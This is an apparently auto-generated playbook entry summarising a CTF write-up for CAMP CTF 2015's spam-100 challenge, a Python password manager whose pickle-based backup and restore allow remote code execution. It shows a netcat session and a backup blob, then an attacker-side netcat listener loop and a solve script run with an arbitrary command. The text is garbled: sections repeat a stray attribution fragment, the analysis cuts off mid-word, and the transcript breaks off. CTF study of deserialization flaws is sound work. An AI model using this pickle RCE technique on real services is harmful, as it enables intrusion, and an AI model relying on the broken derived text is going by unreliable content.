# CAMP CTF 2015: spam-100

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CD6E06982231C3F9`
> Repository: ctfs/write-ups-2015
> Original path: camp-ctf-2015/pwn/spam-100/README.md
> Source: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/camp-ctf-2015/pwn/spam-100/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Camp CTF 2015
**Difficulty:** 

## Description

by polym This writeup is based on following writeups:

## Concept

by polym This writeup is based on following writeups:

## Objective

Reproduce the documented solution for CAMP CTF 2015: spam-100 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Meta

## Tools

netcat, python, file

## Phases

### analysis: Meta

Keywords: Python Pickle pickle Remote Code Execution rce We are given a Python file, which essentially is a Password Manager Service. Running it creates a service that listens on port 1024: We can list, add and remove passwords to sites as well as backup and restore them. The site-password key-value pairs are stored in an dictionary named entries. The vulnerability lies in the spam_backup and spam_restore functions. When a user decides to backup data, pickle is first used to serialize the data u

**Expected:** remote$ python spam.py
[...] 

# On another terminal:
$ nc localhost 1024
Welcome to Super Password Authentication Manager (SPAM)!
Menu:
1) List Passwords
2) Add a Password
3) Remove a Password
4) Backup Passwords
5) Restore backup
1
Listing 0 passwords:
---
Menu:
1) List Passwords
2) Add a Password
3) Remove a Password
4) Backup Passwords
5) Restore backup
2
Enter name of the site: www.secret.com
Enter password: <REDACTED_SECRET>
Password successfully added.
Menu:
1) List Passwords
2) Add a Password
3) Remove a Password
4) Backup Passwords
5) Restore backup
1
Listing 1 passwords:
www.secret.com: secreter
---
Menu:
1) List Passwords
2) Add a Password
3) Remove a Password
4) Backup Passwords
5) Restore backup
4
Your backup: eJzTSCkw4ApWLy8v1ytOTS5KLdFLzs9V5yowBApCBFKLgFwjrmI9AC0+DWg=

Menu:
1) List Passwords
2) Add a Password
3) Remove a Password
4) Backup Passwords
5) Restore backup
3
Enter name of the site which should be deleted: www.secret.com
Entry successfully deleted.
Menu:
1) Li
...
# Terminal 1, listen for a connection on your site
$ while true; do nc -l 5555; done
[...]

# Terminal 2, execute solve.py with first argument being the command to be executed
$ p solve.py 'ls'
[

## Source

- Repository: `ctfs/write-ups-2015`
- Path: `camp-ctf-2015/pwn/spam-100/README.md`
- Commit: `172d7cf5cfc238804e127e299868365bec1c19ee`
- URL: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/camp-ctf-2015/pwn/spam-100/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
